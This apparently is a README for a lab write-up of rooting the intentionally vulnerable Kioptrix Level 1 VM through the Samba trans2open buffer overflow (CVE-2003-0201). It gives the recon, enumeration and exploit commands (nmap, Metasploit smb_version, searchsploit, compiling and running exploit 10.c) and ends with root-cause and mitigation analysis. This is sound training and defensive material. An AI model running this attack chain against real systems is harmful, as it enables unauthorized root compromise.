# KIOPTRIX-LEVEL1-SAMBA-TRANS2OPEN

# 🔐 Kioptrix Level 1 – Samba trans2open Exploitation (CVE-2003-0201)

![Platform](https://img.shields.io/badge/Platform-Kali%20Linux-blue)
![Target](https://img.shields.io/badge/Target-Kioptrix%20Level%201-red)
![Vulnerability](https://img.shields.io/badge/CVE-2003--0201-critical)
![Category](https://img.shields.io/badge/Type-Buffer%20Overflow-orange)
![Difficulty](https://img.shields.io/badge/Difficulty-Beginner--Intermediate-yellow)

---

## ⚠️ Disclaimer

This project was conducted in a controlled lab environment against the intentionally vulnerable **Kioptrix Level 1** virtual machine.

This repository is for:
- Educational purposes
- Ethical hacking practice
- Cybersecurity research

Do NOT attempt these techniques on systems without proper authorization.

---

# 📌 Executive Summary

This repository documents a full compromise of the **Kioptrix Level 1 Boot-to-Root machine**, resulting in **root access** via exploitation of a legacy Samba vulnerability:

> **Samba trans2open Buffer Overflow – CVE-2003-0201**

The attack chain involved:

1. Network discovery
2. Port scanning & service enumeration
3. SMB version detection
4. Vulnerability research
5. Remote Code Execution via buffer overflow
6. Root shell validation
7. Defensive mitigation analysis

---

# 🖥 Lab Environment

| Component | Details |
|------------|----------|
| Attacker Machine | Kali Linux |
| Target Machine | Kioptrix Level 1 |
| Virtualization | VirtualBox |
| Network Mode | Host-Only |
| Target IP | 10.10.0.3 |
| OS (Target) | Linux 2.4.x |

---

# 🧭 Methodology

The assessment followed a structured penetration testing approach:

```
Recon → Enumeration → Vulnerability Identification → Exploitation → Post-Exploitation → Reporting
```

---

# 🔍 Phase 1 – Reconnaissance

### Network Discovery

```bash
netdiscover
```

**Finding:**
- Target identified at `10.10.0.3`
- MAC vendor indicated VirtualBox guest

---

# 🔎 Phase 2 – Scanning & Enumeration

### Aggressive Nmap Scan

```bash
nmap -A -sV 10.10.0.3
```

### Open Ports & Services

| Port | Service | Version |
|------|----------|----------|
| 22 | OpenSSH | 2.9p2 |
| 80 | Apache | 1.3.20 |
| 111 | rpcbind | v2 |
| 139 | Samba SMB | smbd |
| 443 | Apache + SSL | OpenSSL/0.9.6b |

⚠️ SMB (Port 139) identified as a high-value attack surface.

---

# 🧪 Phase 3 – Vulnerability Discovery

### SMB Version Detection (Metasploit)

```bash
msfconsole
use auxiliary/scanner/smb/smb_version
set RHOST 10.10.0.3
run
```

**Result:**
```
Samba 2.2.1a
```

---

### Exploit Research

```bash
searchsploit samba 2.2.1a
```

Identified:
- **trans2open Remote Code Execution**
- Affects Samba versions < 2.2.8
- CVE-2003-0201

---

# 💥 Phase 4 – Exploitation

### Retrieve Exploit

```bash
searchsploit -m multiple/remote/10.c
```

### Compile Exploit

```bash
gcc 10.c -o exploit
```

### Execute Against Target

```bash
./exploit -b 0 10.10.0.3
```

---

# 🎯 Result – Root Access

Verification:

```bash
whoami
id
```

Output:

```
uid=0(root)
```

✅ Successfully obtained root privileges.

---

# 🧠 Technical Analysis – CVE-2003-0201

## Vulnerability Type:
Buffer Overflow

## Affected Component:
`call_trans2open()` function  
`trans2.c` (Samba < 2.2.8)

## Root Cause

- Fixed-size 1024-byte stack buffer
- No bounds checking on user input
- Excess data overwrites saved return address

## Exploitation Flow

1. Malicious SMB request sent
2. Buffer overflow triggered
3. Return address overwritten
4. Execution redirected to injected shellcode
5. Remote code execution achieved

Because Samba runs as **root**, exploitation results in full system compromise.

---

# 🛡 Defensive & Mitigation Strategies

## 1️⃣ Patch Management
Upgrade to:

```
Samba >= 2.2.8a
```

---

## 2️⃣ Network Hardening

- Block external access to ports 139/445
- Restrict SMB access using firewall policies
- Implement VLAN segmentation

---

## 3️⃣ Modern Exploit Mitigations

Modern systems implement:

- ASLR (Address Space Layout Randomization)
- NX Bit (Non-Executable Stack)
- Stack Canaries
- DEP (Data Execution Prevention)

These significantly reduce exploit reliability.

---

# 📂 Repository Structure

```
kioptrix-level1-samba-trans2open/
│
├── README.md
├── scans/
├── exploits/
├── screenshots/
├── docs/
└── lab-setup/
```

---

# 📸 Evidence

(Screenshots stored in `/screenshots`)

- Network discovery
- Nmap scan results
- SMB version detection
- Exploit execution
- Root shell confirmation

---

# 🛠 Tools Used

- Kali Linux
- Netdiscover
- Nmap
- Metasploit Framework
- Searchsploit
- GCC
- VirtualBox

---

# 🎯 Skills Demonstrated

- Network reconnaissance
- Service enumeration
- Vulnerability research
- Exploit development & compilation
- Buffer overflow exploitation
- Linux privilege validation
- Defensive mitigation planning
- Structured penetration testing methodology

---

# 📚 Key Learning Outcomes

- Legacy services pose severe security risks
- Accurate enumeration determines exploit success
- Buffer overflows remain relevant in outdated systems
- Patch management is critical
- Defense-in-depth reduces exploit impact

---

# 👨‍💻 Author

**Manas Jyoti Boro**  
Cybersecurity Enthusiast | Penetration Testing Learner  

---

# 📜 License

This project is licensed under the MIT License – see the LICENSE file for details.

---

⭐ If you found this useful, consider starring the repository.
